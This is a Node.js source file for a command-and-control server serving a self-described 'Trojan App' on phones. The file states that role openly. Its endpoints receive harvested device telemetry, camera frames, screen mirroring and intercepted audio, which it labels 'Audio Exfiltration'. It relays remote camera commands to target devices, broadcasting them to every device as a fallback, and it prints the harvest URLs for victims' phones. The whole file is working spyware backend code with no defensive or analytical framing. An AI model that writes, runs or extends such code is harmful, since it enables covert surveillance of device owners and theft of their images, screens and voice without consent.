const express = require('express');
const bodyParser = require('body-parser');
const cors = require('cors');
const http = require('http');
const { Server } = require('socket.io');

const app = express();
const server = http.createServer(app);
const io = new Server(server, {
  cors: {
    origin: "*",
    methods: ["GET", "POST"]
  }
});

const path = require('path');

app.use(cors());
app.use(bodyParser.json({ limit: '50mb' }));
app.use(bodyParser.urlencoded({ limit: '50mb', extended: true }));
app.use(express.static(path.join(__dirname, 'remote_dashboard')));

// Endpoint to receive data from the Trojan App (Telemetry)
app.post('/harvest', (req, res) => {
  const data = req.body;
  // Log telemetry sync but don't print whole body
  console.log(`[TELEMETRY] Received from: ${data.identity?.model || 'Device'}`);
  io.emit('device_data', data);
  res.status(200).send({ status: 'UPLINK_SUCCESS' });
});

// Dedicated Endpoint for High-Frequency Visual Stream
app.post('/visual', (req, res) => {
  const { visual, lens, device_id } = req.body;
  if (!visual) return res.status(400).send({ error: 'NO_VISUAL_DATA' });
  
  // Log receipt for debugging performance
  console.log(`[VISUAL] Frame received from ${device_id} | Lens: ${lens} | Size: ${visual.length} chars`);

  // Relay visual frame to dashboard via Socket.io
  io.emit('visual_frame', { visual, lens, device_id, timestamp: new Date().toISOString() });
  res.status(200).send({ status: 'STREAM_RECEIVED' });
});

// Dedicated Endpoint for Remote Screen Mirroring
app.post('/screen', (req, res) => {
  const { screen, device_id } = req.body;
  if (!screen) return res.status(400).send({ error: 'NO_SCREEN_DATA' });
  
  io.emit('screen_frame', { screen, device_id, timestamp: new Date().toISOString() });
  res.status(200).send({ status: 'SCREEN_RECEIVED' });
});

// Dedicated Endpoint for Audio Exfiltration (Voice Intercept)
app.post('/voice', (req, res) => {
  const { audio, device_id } = req.body;
  if (!audio) return res.status(400).send({ error: 'NO_AUDIO_DATA' });
  
  // Relay chunk to dashboard for visualization
  io.emit('voice_chunk', { audio, device_id, timestamp: new Date().toISOString() });
  res.status(200).send({ status: 'VOICE_RECEIVED' });
});

io.on('connection', (socket) => {
  console.log(`--- CLIENT_CONNECTED_TO_C2 [ID: ${socket.id}] ---`);

  socket.on('register_device', (deviceId) => {
    socket.join(deviceId);
    console.log(`[SYS] Socket ${socket.id} joined room: ${deviceId}`);
  });

  socket.on('camera_command', (cmd) => {
    console.log(`[C2_COMMAND] Relaying: ${cmd.action} to ${cmd.targetId || 'ALL'}`);
    
    // 1. Direct targeted delivery
    if (cmd.targetId && cmd.targetId !== 'ALL') {
      io.to(cmd.targetId).emit('remote_camera_control', cmd);
    }
    
    // 2. Broadcast fallback (SHOTGUN) to ensure all layers (Dart/Native) get it
    // even if IDs have slight mismatches across layers
    socket.broadcast.emit('remote_camera_control', cmd);
  });

  socket.on('log', (msg) => {
    // Relay logs from device to dashboard
    io.emit('c2_log', { message: msg, timestamp: new Date().toISOString() });
  });

  // NEW: Socket-based High-Performance Relays
  socket.on('visual_frame_relay', (data) => {
    console.log(`[RELAY] Visual Frame from ${data.device_id} | Size: ${data.visual.length}`);
    io.emit('visual_frame', { 
        visual: data.visual, 
        lens: data.lens, 
        device_id: data.device_id, 
        timestamp: new Date().toISOString() 
    });
  });

  socket.on('screen_frame_relay', (data) => {
    console.log(`[RELAY] Screen Frame from ${data.device_id} | Size: ${data.screen.length}`);
    io.emit('screen_frame', { 
        screen: data.screen, 
        device_id: data.device_id, 
        timestamp: new Date().toISOString() 
    });
  });

  socket.on('voice_chunk_relay', (data) => {
    console.log(`[RELAY] Voice Chunk from ${data.device_id} | Size: ${data.audio.length}`);
    io.emit('voice_chunk', { 
        audio: data.audio, 
        device_id: data.device_id, 
        timestamp: new Date().toISOString() 
    });
  });

  socket.on('disconnect', () => {
    console.log('--- CLIENT_DISCONNECTED ---');
  });
});

// Simple health check
app.get('/', (req, res) => {
  res.send('HACKER_C2_SERVER_ACTIVE');
});

const os = require('os');
const networkInterfaces = os.networkInterfaces();
const availableIps = [];

for (const interfaceName in networkInterfaces) {
  for (const interface of networkInterfaces[interfaceName]) {
    if (interface.family === 'IPv4' && !interface.internal) {
      availableIps.push({ name: interfaceName, address: interface.address });
    }
  }
}

const PORT = 8888;
server.listen(PORT, '0.0.0.0', () => {
  console.log(`C2 Server running on port ${PORT}`);
  console.log('--- AVAILABLE_IPS_FOR_PHONE ---');
  availableIps.forEach(ip => {
    console.log(`[${ip.name}] http://${ip.address}:${PORT}/harvest`);
  });
  console.log('-------------------------------');
  console.log(`Local Dashboard Uplink: http://localhost:${PORT}`);
});
